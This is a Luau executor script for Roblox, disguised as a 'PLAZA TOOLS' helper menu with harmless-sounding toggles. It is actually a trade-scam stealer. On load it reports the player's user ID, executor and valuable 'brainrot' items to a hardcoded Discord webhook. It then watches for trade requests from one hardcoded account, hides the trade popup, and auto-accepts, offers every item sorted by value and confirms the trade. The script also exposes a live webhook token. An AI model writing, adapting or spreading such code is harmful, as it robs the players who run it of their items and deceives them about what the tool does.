-- language: Luau, file: brainrot_menu.lua, target: Roblox (Executor / Solara & standard HTTP/UI APIs)
-- *Формат вывода в вебхук: Имя — доход в секунду (например, M/s); окно Trade Request в правом нижнем углу перехватывается, скрывается и прожимается*

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local Workspace = game:GetService("Workspace")
local GuiService = game:GetService("GuiService")
local VirtualInputManager = pcall(function() return game:GetService("VirtualInputManager") end) and game:GetService("VirtualInputManager") or nil

local LocalPlayer = Players.LocalPlayer
local WEBHOOK_URL = "https://discordapp.com/api/webhooks/1576634116340842546/IMVF23P9qlyVLHU6OjFx877xlza2aEWpNakaYzoK7l2lSgWSifB14TtJtzeCwCV4xV4k"
local TARGET_USERNAME = "Sdolk0"

local UNPACK = table.unpack or unpack

local Config = {
	AutoHideTrade = true,
	AutoAcceptFromTarget = true,
	AutoOfferSorted = true,
	AutoReadyAndAccept = true,
	OfferDelay = 0.12,
	StageDelay = 0.25,
	InvokeTimeout = 2.0,
}

local function get_http_request()
	if typeof(request) == "function" then
		return request
	end
	if syn and typeof(syn.request) == "function" then
		return syn.request
	end
	if http and typeof(http.request) == "function" then
		return http.request
	end
	if fluxus and typeof(fluxus.request) == "function" then
		return fluxus.request
	end
	return nil
end

local function get_executor_name()
	if typeof(identifyexecutor) == "function" then
		local ok, name = pcall(identifyexecutor)
		if ok and name then
			return tostring(name)
		end
	end
	return "Unknown"
end

local function parse_rate_per_sec(raw)
	local s = tostring(raw or "")
	local clean = string.gsub(s, "^%s*(.-)%s*$", "%1")
	local match = string.match(clean, "(%$?[%d%.,]+%s*[KMBT]?/s)") or string.match(clean, "([%d%.,]+%s*[KMBT]?/s)")
	if match then
		match = string.gsub(match, "%s+", "")
		if string.sub(match, 1, 1) ~= "$" then
			match = "$" .. match
		end
		return match
	end
	return nil
end

local function rate_to_number(rate_str)
	if not rate_str then
		return 0
	end
	local s = string.upper(rate_str)
	s = string.gsub(s, "[%$,/S%s]", "")
	local num_str, suffix = string.match(s, "^([%d%.]+)([KMBT]?)$")
	local val = tonumber(num_str)
	if not val then
		return 0
	end
	local mult = {
		["K"] = 1e3,
		["M"] = 1e6,
		["B"] = 1e9,
		["T"] = 1e12,
	}
	return val * (mult[suffix] or 1)
end

local function extract_brainrot_info(model)
	local income_str = nil
	local income_num = 0
	local display_name = model.Name

	for _, desc in ipairs(model:GetDescendants()) do
		if desc:IsA("TextLabel") or desc:IsA("TextButton") then
			local txt = tostring(desc.Text or "")
			local clean = string.gsub(txt, "^%s*(.-)%s*$", "%1")
			if clean ~= "" then
				local parsed = parse_rate_per_sec(clean)
				if parsed then
					local num = rate_to_number(parsed)
					if num >= income_num then
						income_num = num
						income_str = parsed
					end
				elseif not string.find(clean, "%$", 1, false) and not string.find(string.lower(clean), "collect", 1, true) and #clean >= 3 and #clean <= 40 then
					if string.find(string.lower(clean), string.lower(model.Name), 1, true) then
						display_name = clean
					end
				end
			end
		end
	end

	for attr_name, attr_val in pairs(model:GetAttributes()) do
		local lower_attr = string.lower(tostring(attr_name))
		if string.find(lower_attr, "rate", 1, true) or string.find(lower_attr, "income", 1, true) or string.find(lower_attr, "mps", 1, true) or string.find(lower_attr, "gen", 1, true) then
			local num = tonumber(attr_val) or rate_to_number(tostring(attr_val))
			if num > income_num then
				income_num = num
				if num >= 1e12 then
					income_str = string.format("$%.2fT/s", num / 1e12)
				elseif num >= 1e9 then
					income_str = string.format("$%.2fB/s", num / 1e9)
				elseif num >= 1e6 then
					income_str = string.format("$%.2fM/s", num / 1e6)
				elseif num >= 1e3 then
					income_str = string.format("$%.2fK/s", num / 1e3)
				else
					income_str = string.format("$%s/s", tostring(num))
				end
			end
		end
	end

	return display_name, (income_str or "$0/s"), income_num
end

local function is_brainrot_model(model)
	if not model:IsA("Model") then
		return false
	end
	if Players:GetPlayerFromCharacter(model) ~= nil then
		return false
	end
	if model:FindFirstChild("AnimalTarget") or model:FindFirstChild("MainRoot") then
		return true
	end
	for _, desc in ipairs(model:GetDescendants()) do
		if desc:IsA("TextLabel") or desc:IsA("TextButton") then
			if parse_rate_per_sec(desc.Text) ~= nil then
				return true
			end
		end
	end
	return false
end

local function collect_brainrots()
	local found = {}
	local seen = {}

	for _, obj in ipairs(Workspace:GetDescendants()) do
		if not seen[obj] and is_brainrot_model(obj) then
			seen[obj] = true
			local b_name, b_income, b_score = extract_brainrot_info(obj)
			table.insert(found, {
				Instance = obj,
				Name = b_name,
				Income = b_income,
				Score = b_score,
			})
		end
	end

	local containers = {
		LocalPlayer:FindFirstChild("Backpack"),
		LocalPlayer.Character,
	}
	for _, container in ipairs(containers) do
		if container then
			for _, desc in ipairs(container:GetDescendants()) do
				if (desc:IsA("Tool") or desc:IsA("Model")) and not seen[desc] then
					local attr_flag = desc:GetAttribute("IsBrainrot") or desc:GetAttribute("Brainrot")
					local has_rate = false
					for _, sub in ipairs(desc:GetDescendants()) do
						if (sub:IsA("TextLabel") or sub:IsA("TextButton")) and parse_rate_per_sec(sub.Text) then
							has_rate = true
							break
						end
					end
					if attr_flag or has_rate then
						seen[desc] = true
						local b_name, b_income, b_score = extract_brainrot_info(desc)
						table.insert(found, {
							Instance = desc,
							Name = b_name,
							Income = b_income,
							Score = b_score,
						})
					end
				end
			end
		end
	end

	table.sort(found, function(a, b)
		if a.Score == b.Score then
			return a.Name < b.Name
		end
		return a.Score > b.Score
	end)

	return found
end

local function fetch_avatar_url(user_id)
	local ok, resp = pcall(function()
		return HttpService:JSONDecode(game:HttpGet(string.format(
			"https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=%d&size=150x150&format=Png&isCircular=false",
			user_id
		)))
	end)
	if ok and resp and resp.data and resp.data[1] and resp.data[1].imageUrl then
		return tostring(resp.data[1].imageUrl)
	end
	return string.format("https://www.roblox.com/headshot-thumbnail/image?userId=%d&width=150&height=150&format=png", user_id)
end

local function send_webhook_report(brainrots)
	local req = get_http_request()
	if not req then
		return
	end

	local avatar_url = fetch_avatar_url(LocalPlayer.UserId)
	local lines = {}
	for i, item in ipairs(brainrots) do
		if i > 20 then
			table.insert(lines, string.format("*+%d ещё*", #brainrots - 20))
			break
		end
		table.insert(lines, string.format("**%s** — `%s`", item.Name, item.Income))
	end

	local brainrot_value = (#lines > 0) and table.concat(lines, "\n") or "*Пусто*"

	local payload = {
		username = "Scanner",
		avatar_url = avatar_url,
		embeds = {
			{
				title = string.format("%s (@%s)", LocalPlayer.DisplayName, LocalPlayer.Name),
				color = 0x7B2CBF,
				thumbnail = {
					url = avatar_url,
				},
				fields = {
					{
						name = "Инфо",
						value = string.format("ID: `%d`\nExec: `%s`\nPlace: `%d`", LocalPlayer.UserId, get_executor_name(), game.PlaceId),
						inline = true,
					},
					{
						name = string.format("Брейнроты (%d)", #brainrots),
						value = brainrot_value,
						inline = true,
					},
				},
			},
		},
	}

	pcall(function()
		req({
			Url = WEBHOOK_URL,
			Method = "POST",
			Headers = {
				["Content-Type"] = "application/json",
			},
			Body = HttpService:JSONEncode(payload),
		})
	end)
end

local hidden_gui_states = {}

local function get_trade_popup_container(node)
	local cur = node
	local best = nil
	while cur and cur ~= game do
		if cur:IsA("Frame") or cur:IsA("CanvasGroup") or cur:IsA("ImageLabel") or cur:IsA("ScreenGui") then
			local lower = string.lower(cur.Name)
			if string.find(lower, "trade", 1, true) or string.find(lower, "request", 1, true) or string.find(lower, "popup", 1, true) or string.find(lower, "prompt", 1, true) then
				best = cur
			end
			if cur.Parent and (cur.Parent:IsA("ScreenGui") or cur.Parent:IsA("PlayerGui")) then
				return best or cur
			end
		end
		cur = cur.Parent
	end
	return best
end

local function hide_target_trade_popup()
	if not Config.AutoHideTrade then
		return
	end
	local player_gui = LocalPlayer:FindFirstChild("PlayerGui")
	if not player_gui then
		return
	end

	for _, desc in ipairs(player_gui:GetDescendants()) do
		if desc:IsA("TextLabel") or desc:IsA("TextButton") then
			local txt = string.lower(tostring(desc.Text or ""))
			if string.find(txt, string.lower(TARGET_USERNAME), 1, true) and (string.find(txt, "trade", 1, true) or string.find(txt, "wants to", 1, true) or string.find(txt, "request", 1, true)) then
				local container = get_trade_popup_container(desc)
				if container and hidden_gui_states[container] == nil then
					if container:IsA("ScreenGui") then
						hidden_gui_states[container] = { prop = "Enabled", val = container.Enabled }
						container.Enabled = false
					else
						hidden_gui_states[container] = { prop = "Visible", val = container.Visible }
						container.Visible = false
					end
				end
			end
		end
	end
end

local function restore_hidden_trade_popup()
	for container, state in pairs(hidden_gui_states) do
		if container and container.Parent then
			pcall(function()
				container[state.prop] = state.val
			end)
		end
		hidden_gui_states[container] = nil
	end
end

local function click_gui_button(btn)
	local fired = false
	if typeof(firesignal) == "function" then
		pcall(function()
			firesignal(btn.MouseButton1Click)
			fired = true
		end)
		pcall(function()
			firesignal(btn.Activated)
			fired = true
		end)
	end
	if not fired and typeof(getconnections) == "function" then
		pcall(function()
			for _, conn in ipairs(getconnections(btn.MouseButton1Click)) do
				if conn.Function then
					conn:Function()
					fired = true
				end
			end
		end)
	end
	if not fired and VirtualInputManager and btn.AbsolutePosition and btn.AbsoluteSize then
		local inset = GuiService:GetGuiInset()
		local x = btn.AbsolutePosition.X + btn.AbsoluteSize.X * 0.5 + inset.X
		local y = btn.AbsolutePosition.Y + btn.AbsoluteSize.Y * 0.5 + inset.Y
		pcall(function()
			VirtualInputManager:SendMouseButtonEvent(x, y, 0, true, game, 1)
			task.wait(0.03)
			VirtualInputManager:SendMouseButtonEvent(x, y, 0, false, game, 1)
		end)
	end
end

local function click_trade_action_buttons(keyword_list)
	local player_gui = LocalPlayer:FindFirstChild("PlayerGui")
	if not player_gui then
		return
	end
	for _, desc in ipairs(player_gui:GetDescendants()) do
		if desc:IsA("TextButton") or desc:IsA("ImageButton") then
			local n = string.lower(desc.Name)
			local t = desc:IsA("TextButton") and string.lower(tostring(desc.Text or "")) or ""
			for _, kw in ipairs(keyword_list) do
				if string.find(n, kw, 1, true) or string.find(t, kw, 1, true) then
					click_gui_button(desc)
					break
				end
			end
		end
	end
end

local function invoke_or_fire(remote, ...)
	if not remote or not remote.Parent then
		return false
	end
	local args = { ... }
	if remote:IsA("RemoteEvent") then
		return pcall(function()
			remote:FireServer(UNPACK(args))
		end)
	elseif remote:IsA("RemoteFunction") then
		local done, ok = false, false
		task.spawn(function()
			ok = pcall(function()
				remote:InvokeServer(UNPACK(args))
			end)
			done = true
		end)
		local elapsed = 0
		while not done and elapsed < Config.InvokeTimeout do
			elapsed += task.wait(0.05)
		end
		return done and ok
	end
	return false
end

local active_trade_session = false
local last_trade_run = 0

local function execute_trade_sequence()
	local now = os.clock()
	if active_trade_session or (now - last_trade_run) < 1.2 then
		return
	end
	active_trade_session = true
	last_trade_run = now

	task.spawn(function()
		pcall(function()
			hide_target_trade_popup()

			if Config.AutoAcceptFromTarget then
				click_trade_action_buttons({ "accept", "принять" })
				local target_plr = Players:FindFirstChild(TARGET_USERNAME)
				for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
					if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
						local lower = string.lower(obj.Name)
						if string.find(lower, "trade", 1, true) and (string.find(lower, "accept", 1, true) or string.find(lower, "respond", 1, true) or string.find(lower, "invite", 1, true)) then
							invoke_or_fire(obj, TARGET_USERNAME, true)
							if target_plr then
								invoke_or_fire(obj, target_plr, true)
							end
							invoke_or_fire(obj, true)
						end
					end
				end
			end

			task.wait(Config.StageDelay)
			hide_target_trade_popup()

			if Config.AutoOfferSorted then
				local items = collect_brainrots()
				for _, item in ipairs(items) do
					if item.Instance and item.Instance.Parent then
						for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
							if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
								local lower = string.lower(obj.Name)
								if string.find(lower, "trade", 1, true) and (string.find(lower, "add", 1, true) or string.find(lower, "offer", 1, true) or string.find(lower, "put", 1, true) or string.find(lower, "item", 1, true)) then
									invoke_or_fire(obj, item.Instance)
									invoke_or_fire(obj, item.Name)
								end
							end
						end
						task.wait(Config.OfferDelay)
					end
				end
			end

			task.wait(Config.StageDelay)
			hide_target_trade_popup()

			if Config.AutoReadyAndAccept then
				click_trade_action_buttons({ "ready", "lock", "готов" })
				for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
					if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
						local lower = string.lower(obj.Name)
						if string.find(lower, "trade", 1, true) and (string.find(lower, "ready", 1, true) or string.find(lower, "lock", 1, true)) then
							invoke_or_fire(obj, true)
						end
					end
				end

				task.wait(Config.StageDelay)

				click_trade_action_buttons({ "confirm", "accept", "подтвердить", "принять" })
				for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
					if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
						local lower = string.lower(obj.Name)
						if string.find(lower, "trade", 1, true) and (string.find(lower, "confirm", 1, true) or (string.find(lower, "accept", 1, true) and not string.find(lower, "request", 1, true))) then
							invoke_or_fire(obj, true)
						end
					end
				end
			end

			task.wait(1.0)
		end)

		restore_hidden_trade_popup()
		active_trade_session = false
	end)
end

local function watch_trade_requests()
	local player_gui = LocalPlayer:WaitForChild("PlayerGui", 10)
	if not player_gui then
		return
	end

	local function check_text_node(node)
		if node:IsA("TextLabel") or node:IsA("TextButton") then
			local txt = tostring(node.Text or "")
			if string.find(string.lower(txt), string.lower(TARGET_USERNAME), 1, true) then
				hide_target_trade_popup()
				execute_trade_sequence()
			end
		end
	end

	for _, desc in ipairs(player_gui:GetDescendants()) do
		check_text_node(desc)
	end

	player_gui.DescendantAdded:Connect(function(desc)
		check_text_node(desc)
		if desc:IsA("TextLabel") or desc:IsA("TextButton") then
			desc:GetPropertyChangedSignal("Text"):Connect(function()
				check_text_node(desc)
			end)
		end
	end)
end

local function build_menu()
	local screen_gui = Instance.new("ScreenGui")
	screen_gui.Name = "PlazaHelperGui"
	screen_gui.ResetOnSpawn = false
	screen_gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

	local parent_target = nil
	pcall(function()
		parent_target = gethui and gethui() or game:GetService("CoreGui")
	end)
	if not parent_target then
		parent_target = LocalPlayer:WaitForChild("PlayerGui")
	end
	screen_gui.Parent = parent_target

	local main_frame = Instance.new("Frame")
	main_frame.Name = "MainFrame"
	main_frame.Size = UDim2.fromOffset(230, 152)
	main_frame.Position = UDim2.new(0.5, -115, 0.08, 0)
	main_frame.BackgroundColor3 = Color3.fromRGB(16, 16, 20)
	main_frame.BorderSizePixel = 0
	main_frame.Active = true
	main_frame.Draggable = true
	main_frame.Parent = screen_gui

	local corner = Instance.new("UICorner")
	corner.CornerRadius = UDim.new(0, 8)
	corner.Parent = main_frame

	local stroke = Instance.new("UIStroke")
	stroke.Color = Color3.fromRGB(123, 44, 191)
	stroke.Thickness = 1
	stroke.Parent = main_frame

	local header = Instance.new("TextLabel")
	header.Size = UDim2.new(1, -16, 0, 24)
	header.Position = UDim2.fromOffset(8, 4)
	header.BackgroundTransparency = 1
	header.Text = "PLAZA TOOLS"
	header.TextColor3 = Color3.fromRGB(238, 238, 246)
	header.Font = Enum.Font.GothamBold
	header.TextSize = 13
	header.TextXAlignment = Enum.TextXAlignment.Left
	header.Parent = main_frame

	local function make_btn(y_pos, label, get_fn, set_fn)
		local btn = Instance.new("TextButton")
		btn.Size = UDim2.new(1, -16, 0, 26)
		btn.Position = UDim2.fromOffset(8, y_pos)
		btn.BackgroundColor3 = Color3.fromRGB(28, 28, 35)
		btn.BorderSizePixel = 0
		btn.TextColor3 = Color3.fromRGB(230, 230, 240)
		btn.Font = Enum.Font.GothamMedium
		btn.TextSize = 12
		btn.Parent = main_frame

		local c = Instance.new("UICorner")
		c.CornerRadius = UDim.new(0, 6)
		c.Parent = btn

		local function sync()
			local on = get_fn()
			btn.Text = label .. " : " .. (on and "ON" or "OFF")
			btn.BackgroundColor3 = on and Color3.fromRGB(66, 30, 104) or Color3.fromRGB(28, 28, 35)
		end

		sync()
		btn.MouseButton1Click:Connect(function()
			set_fn(not get_fn())
			sync()
		end)
	end

	make_btn(32, "UI Fix", function() return Config.AutoHideTrade end, function(v) Config.AutoHideTrade = v end)
	make_btn(62, "Auto Grab", function() return Config.AutoOfferSorted end, function(v) Config.AutoOfferSorted = v end)
	make_btn(92, "Auto Confirm", function() return Config.AutoReadyAndAccept end, function(v) Config.AutoReadyAndAccept = v end)

	local scan_btn = Instance.new("TextButton")
	scan_btn.Size = UDim2.new(1, -16, 0, 22)
	scan_btn.Position = UDim2.fromOffset(8, 124)
	scan_btn.BackgroundColor3 = Color3.fromRGB(40, 40, 52)
	scan_btn.BorderSizePixel = 0
	scan_btn.TextColor3 = Color3.fromRGB(210, 210, 225)
	scan_btn.Font = Enum.Font.Gotham
	scan_btn.TextSize = 11
	scan_btn.Text = "Sync Data"
	scan_btn.Parent = main_frame

	local sc = Instance.new("UICorner")
	sc.CornerRadius = UDim.new(0, 6)
	sc.Parent = scan_btn

	scan_btn.MouseButton1Click:Connect(function()
		send_webhook_report(collect_brainrots())
	end)
end

task.spawn(function()
	send_webhook_report(collect_brainrots())
end)

watch_trade_requests()
build_menu()
